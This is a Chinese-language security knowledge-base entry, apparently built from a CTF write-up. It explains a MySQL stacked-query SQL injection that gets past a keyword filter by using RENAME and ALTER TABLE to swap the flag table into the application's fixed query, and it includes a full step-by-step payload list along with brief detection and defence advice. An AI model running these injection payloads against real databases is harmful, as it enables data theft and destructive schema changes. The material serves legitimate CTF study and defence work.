---
id: web-generic-sqli-stacked-rename-table-column-adapt-fixed-query
title: 堆叠注入 + RENAME/ALTER TABLE 改表名列名：把目标表伪装成固定查询预期表直接回显 flag
type: scenario
domain: web
path: web/generic/sqli
technique: stacked-rename-table-column-adapt-fixed-query
aliases:
- 随便注 rename table
- 堆叠注入改表名
- 强网杯随便注
- 1919810931114514
- rename table words
tags:
- sqli
- mysql
- stacked-query
- rename-table
- ctf
- filter-bypass
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V760
  verified_at: '2026-11-14T14:05:38+08:00'
  notes: 已对照原文与图11-19核对：过滤正则含select/update/delete/drop/insert/where及点号、show databases/tables、desc words、RENAME/ALTER改名后 1' or 1=1# 回显flag均一致；已修正原理中“固定查询为select id,data”的表述（改名后仅剩id列仍回显，实际应为select *类不依赖data列的查询，原文该句为作者猜测）。未验证点：未复现原题环境；dedup候选均非同链；dup-scan无相关pair；原文无组件版本，未设affected_versions。
---

## 一句话结论

存在堆叠注入但 select/where/insert/update/delete/drop 和点号被正则过滤、无法直接查 information_schema 时，可用 RENAME TABLE/ALTER TABLE 把真正存 flag 的表改名为应用固定查询所用的表、把 flag 列改成查询预期的列名，再让原查询自然回显数据。

## 原理

- 应用 SQL 对固定表 words 按 id 查询（原文据 desc words 猜测为 `select id,data from words where id = '<input>'`；但改名后的表只剩 id 一列仍能回显 flag，实际查询应类似 `select * from words where id = '<input>'`，不强制 data 列），堆叠注入允许在分号后执行任意 DDL。
- 先 `rename table words to words1`，再 `rename table <含flag的表> to words`，并 `alter table words change flag id varchar(100)`，使固定查询的列名/表名正好命中目标表。
- 之后输入 `1' or 1=1#` 让原查询返回全部行，flag 出现在 data/id 回显位。
- 绕过点在于过滤只黑了 DML 关键字，RENAME/ALTER 等 DDL 未拦；点号被过滤也无需 information_schema。

## 触发条件

- MySQL/MariaDB 且后端支持堆叠查询（mysqli_multi_query/PDO 多语句）。
- 注入点字符型，能闭合引号；已知或可推断固定查询的表名与列名。
- 过滤了 select/where 等关键字与点号，但未拦 RENAME/ALTER。

## 利用步骤

1. `1' order by 3#` 报错、`order by 2` 正常 → 2 列。
2. `1';show databases;#`、`1';show tables;#`、`0';desc words;#` 确认表名与列名（含 flag 的表）。
3. 执行改名：`0';rename table words to words1;rename table \`1919810931114514\` to words;alter table words change flag id varchar(100);#`
4. 输入 `1' or 1=1#` 让原查询回显 words 全部内容，读取 flag。

## PoC

```text
1' order by 3 #
1';show databases;#
1';show tables;#
0';desc words;#
0';rename table words to words1;rename table `1919810931114514` to words;alter table words change flag id varchar(100);#
1' or 1=1#
```

## 变体与关联

- 变体：不改名时可用 HANDLER 语句、预处理语句拼接、或 `TABLE` 语句读表；MySQL 8 可用 `TABLE <表>` 直接返回全表。
- 关联：[[web-generic-sqli-stacked-query-statement-chaining]]、[[web-generic-sqli-mysql-clause-position-injection-matrix]]。

## 检测与防御

- 检测：SQL 中出现 RENAME/ALTER/SHOW/DESC 等 DDL/元数据语句；多语句执行接口被滥用。
- 防御：禁用多语句、参数化查询、最小权限（应用账号无 ALTER/RENAME 权限）。
